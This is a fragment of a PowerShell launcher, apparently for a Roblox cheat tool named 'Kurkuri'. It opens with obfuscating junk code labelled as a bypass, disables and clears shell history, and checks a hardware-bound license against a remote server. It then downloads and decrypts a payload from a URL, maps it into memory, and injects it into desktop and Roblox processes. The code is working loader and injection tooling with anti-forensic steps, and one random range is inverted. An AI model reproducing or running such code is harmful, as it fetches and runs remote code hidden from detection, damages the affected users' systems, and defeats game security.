    $nfemib = @(160, 826, 83) | ForEach-Object { $_ * 4 } | Measure-Object -Sum | Select-Object -ExpandProperty Sum
    Remove-Variable -Name 'nfemib' -ErrorAction SilentlyContinue
    $nshv = -join ((68..89) | Get-Random -Count 5 | ForEach-Object { [char]$_ })
    Remove-Variable -Name 'nshv' -ErrorAction SilentlyContinue
    $nvxc = Get-Random -Minimum 6906 -Maximum 8367
    Remove-Variable -Name 'nvxc' -ErrorAction SilentlyContinue
    $numx = -join ((70..84) | Get-Random -Count 7 | ForEach-Object { [char]$_ })
    Remove-Variable -Name 'numx' -ErrorAction SilentlyContinue
    $nnmckt = [Convert]::ToString((Get-Random -Minimum 5623 -Maximum 6193), 8)
    Remove-Variable -Name 'nnmckt' -ErrorAction SilentlyContinue
    $nxkwi = ('prism' + 'pixel') -replace '[aeiou]', '_' -replace '_+', '.'
    Remove-Variable -Name 'nxkwi' -ErrorAction SilentlyContinue
    $nunqcn = (Get-Date).ToUniversalTime().AddMinutes(-19).ToString('HH:mm')
    Remove-Variable -Name 'nunqcn' -ErrorAction SilentlyContinue
    $nnmsgs = Get-Random -Minimum 5856 -Maximum 6937
    Remove-Variable -Name 'nnmsgs' -ErrorAction SilentlyContinue
    $nhcfeu = [Guid]::NewGuid().ToString('N').Substring(0, 8).ToUpperInvariant()
    Remove-Variable -Name 'nhcfeu' -ErrorAction SilentlyContinue
    $ngexmn = [Convert]::ToString((Get-Random -Minimum 8255 -Maximum 2184), 8)
    Remove-Variable -Name 'ngexmn' -ErrorAction SilentlyContinue
    } catch { }
}

function Main-Launcher {
    try { Invoke-BypassNoise } catch { }
    try { Set-PSReadLineOption -HistorySaveStyle SaveNothing -ErrorAction SilentlyContinue } catch { }
    try { Clear-History -ErrorAction SilentlyContinue } catch { }
    try { Remove-PsHistoryTraces } catch { }
    if ($script:ScrubOnly) {
        Invoke-Scrub
        Clear-LauncherConsole
        return
    }
    Write-Banner

    if ($TestMap) {
        try {
            Initialize-Shim
            $blob = Get-PayloadBytes $PayloadUrl
            $pe = $blob
            if (-not (Test-PeMagic $blob)) { $pe = Decrypt-Payload $blob }
            Write-Ok ("payload ready ({0} KB)" -f [Math]::Round($pe.Length / 1KB))
            $base = [Kurkuri.Core]::Map($pe)
            if ($base -eq 0) { Fail 'failed to map the core into this process'; return }
            Write-Ok ("mapped at 0x{0:X}" -f $base)
            Write-Info 'test mode: mapped, idling until the menu closes'
            $seen = $false
            for ($i = 0; $i -lt 40; $i++) {
                Start-Sleep -Milliseconds 250
                if ([Kurkuri.Native]::IsAlive()) { $seen = $true; break }
            }
            if (-not $seen) { Write-Err 'window did not appear'; return }
            for ($i = 0; $i -lt 240; $i++) {
                Start-Sleep -Milliseconds 250
                if (-not [Kurkuri.Native]::IsAlive()) { break }
            }
        } catch {
            Fail $_.Exception.Message
        }
        return
    }

    try {
        $script:Hwid = Get-LocalHwid
    } catch {
        Fail ("cannot compute hwid: {0}" -f $_.Exception.Message)
        return
    }
    if ($script:Hwid.Length -ge 16) {
        Write-Host ((Paint '  hwid ' '628FDB') + (Paint $script:Hwid '4D72B9'))
    }

    Write-Info 'connecting to license server...'
    $lic = Get-License $LicUrl
    if ($null -eq $lic) { Fail 'license server unreachable - try again'; return }
    Write-Ok 'license server ready'

    $key = Read-LoginKey $lic
    if (-not $key) { Fail 'login cancelled'; return }

    $state = Get-KeyState $script:KeyHash $lic
    if ($state -ne 'ok') { Fail 'key is no longer valid'; return }
    Write-Host ((Paint '  [+] ' '7FA9EE') + (Paint 'welcome back' 'C2CEE6') + (Paint ("  hwid {0}" -f $script:Hwid.Substring(0, 16)) '4D72B9'))
    try { Initialize-Shim } catch { }

    Write-Info 'injecting...'
    $ok = $false
    $pe = $null
    try {
        $blob = Get-PayloadBytes $PayloadUrl
        $pe = $blob
        if (-not (Test-PeMagic $blob)) { $pe = Decrypt-Payload $blob }
    } catch { $pe = $null }
    if ($null -ne $pe -and (Test-PeMagic $pe)) {
        $cfgOk = $false
        try { New-HostConfig $pe; $cfgOk = $true } catch { $cfgOk = $false }
        if ($cfgOk) {
            $robloxUp = $false
            try { $robloxUp = ([Kurkuri.Native]::RobloxPids().Length -gt 0) } catch { }
            $desk = $false
            try { $desk = Start-DeskInject $pe } catch { $desk = $false }
            if ($desk) {
                if ($robloxUp) {
                    $ok = Wait-RobloxLive 9000
                    if (-not $ok) { $ok = Start-RobloxInject $pe }
                } else {
                    $ok = $true
                }
            }
            if (-not $ok) { $ok = Start-RobloxInject $pe }
        }
    }
    if (-not $ok) { $ok = Start-HostProcess }
    if (-not $ok) {
        Fail 'injection failed'
        return
    }
    Write-Ok 'injected - insert = menu, f8 = overlay'
    Clear-LauncherConsole
}

if ($env:Z1 -eq '1') {
    Host-Main
} else {
    Main-Launcher
}
